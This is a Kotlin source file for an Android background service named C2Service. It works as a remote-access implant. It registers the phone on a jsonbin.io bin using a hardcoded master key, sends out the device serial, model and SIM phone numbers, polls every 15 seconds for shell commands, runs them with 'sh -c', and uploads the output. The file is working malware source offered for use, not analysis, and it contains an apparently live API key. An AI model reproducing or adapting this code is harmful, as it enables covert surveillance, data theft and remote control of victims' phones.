package com.sys.service

import android.app.Service
import android.content.Context
import android.content.Intent
import android.os.Build
import android.os.IBinder
import android.telephony.SubscriptionManager
import android.util.Log
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONObject
import java.io.IOException
import java.util.concurrent.TimeUnit

class C2Service : Service() {
    // === APKI JSONBIN DETAILS ===
    private val BIN_ID = "6b0dae849ae09061bb8c68d7" 
    private val MASTER_KEY = "\$2a\$10\$MHJHvlpmxqb1qzaRJuFyEOzZA2ndr4rCJ/TTUE1Kodz/xIagS58je"
    private val USER_ID = "YOUR_USER_ID" // Build time pe inject hoga

    private val SID = Build.SERIAL + "_" + Build.MODEL
    private var isRunning = true
    private val client = OkHttpClient.Builder()
        .connectTimeout(15, TimeUnit.SECONDS)
        .build()

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        Thread {
            registerDevice()
            while (isRunning) {
                try { pollCommands() } catch (e: Exception) { }
                Thread.sleep(15000) // 15 seconds
            }
        }.start()
        return START_STICKY
    }

    private fun headers(): Headers {
        return Headers.Builder()
            .add("X-Master-Key", MASTER_KEY)
            .add("Content-Type", "application/json")
            .build()
    }

    private fun registerDevice() {
        var sim1 = "N/A"
        var sim2 = "N/A"
        try {
            if (androidx.core.content.ContextCompat.checkSelfPermission(this, android.Manifest.permission.READ_PHONE_STATE) == android.content.pm.PackageManager.PERMISSION_GRANTED) {
                val sm = getSystemService(Context.TELEPHONY_SUBSCRIPTION_SERVICE) as SubscriptionManager
                val subs = sm.activeSubscriptionInfoList
                if (subs != null && subs.isNotEmpty()) {
                    sim1 = subs[0].number ?: "Unknown"
                    if (subs.size > 1) sim2 = subs[1].number ?: "Unknown"
                }
            }
        } catch (e: Exception) { }

        val getReq = Request.Builder()
            .url("https://api.jsonbin.io/v3/b/$BIN_ID/latest")
            .headers(headers())
            .get()
            .build()

        client.newCall(getReq).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) { Log.e("JSONBIN", "Failed: ${e.message}") }
            override fun onResponse(call: Call, response: Response) {
                val body = response.body?.string() ?: return
                try {
                    val root = JSONObject(body).getJSONObject("record")
                    val devices = root.optJSONObject("devices") ?: JSONObject()
                    
                    val deviceInfo = JSONObject().apply {
                        put("device_id", SID)
                        put("user_id", USER_ID)
                        put("model", Build.MODEL)
                        put("status", "online")
                        put("sim1", sim1)
                        put("sim2", sim2)
                        put("last_seen", System.currentTimeMillis())
                    }
                    devices.put(SID, deviceInfo)
                    root.put("devices", devices)

                    val updateReq = Request.Builder()
                        .url("https://api.jsonbin.io/v3/b/$BIN_ID")
                        .headers(headers())
                        .put(root.toString().toRequestBody("application/json".toMediaType()))
                        .build()
                    client.newCall(updateReq).execute().close()
                    Log.d("JSONBIN", "Device Registered")
                } catch (e: Exception) { Log.e("JSONBIN", "Parse Error: ${e.message}") }
            }
        })
    }

    private fun pollCommands() {
        val getReq = Request.Builder()
            .url("https://api.jsonbin.io/v3/b/$BIN_ID/latest")
            .headers(headers())
            .get()
            .build()

        client.newCall(getReq).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) {}
            override fun onResponse(call: Call, response: Response) {
                val body = response.body?.string() ?: return
                try {
                    val root = JSONObject(body).getJSONObject("record")
                    val commands = root.optJSONObject("commands") ?: return
                    val myCmds = commands.optJSONObject(SID) ?: return
                    
                    val keys = myCmds.keys()
                    while (keys.hasNext()) {
                        val key = keys.next()
                        val cmd = myCmds.getJSONObject(key).getString("cmd")
                        val output = execCmd(cmd)
                        uploadData("cmd_output", output)
                        
                        myCmds.remove(key)
                    }
                    if (myCmds.length() == 0) commands.remove(SID)
                    root.put("commands", commands)
                    
                    val updateReq = Request.Builder()
                        .url("https://api.jsonbin.io/v3/b/$BIN_ID")
                        .headers(headers())
                        .put(root.toString().toRequestBody("application/json".toMediaType()))
                        .build()
                    client.newCall(updateReq).execute().close()
                } catch (e: Exception) {}
            }
        })
    }

    private fun execCmd(cmd: String): String {
        return try {
            val p = Runtime.getRuntime().exec(arrayOf("sh", "-c", cmd))
            val reader = p.inputStream.bufferedReader()
            val sb = StringBuilder()
            var line: String?
            while (reader.readLine().also { line = it } != null) { sb.append(line).append("\n") }
            p.waitFor()
            sb.toString()
        } catch (e: Exception) { "error" }
    }

    private fun uploadData(type: String, content: String) {
        val getReq = Request.Builder()
            .url("https://api.jsonbin.io/v3/b/$BIN_ID/latest")
            .headers(headers())
            .get()
            .build()

        client.newCall(getReq).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) {}
            override fun onResponse(call: Call, response: Response) {
                val body = response.body?.string() ?: return
                try {
                    val root = JSONObject(body).getJSONObject("record")
                    val results = root.optJSONObject("results") ?: JSONObject()
                    
                    val resObj = JSONObject().apply {
                        put("device_id", SID)
                        put("type", type)
                        put("content", content)
                        put("timestamp", System.currentTimeMillis())
                    }
                    results.put(System.currentTimeMillis().toString(), resObj)
                    root.put("results", results)

                    val updateReq = Request.Builder()
                        .url("https://api.jsonbin.io/v3/b/$BIN_ID")
                        .headers(headers())
                        .put(root.toString().toRequestBody("application/json".toMediaType()))
                        .build()
                    client.newCall(updateReq).execute().close()
                } catch (e: Exception) {}
            }
        })
    }

    override fun onDestroy() {
        isRunning = false
        super.onDestroy()
    }
    override fun onBind(intent: Intent?): IBinder? = null
}
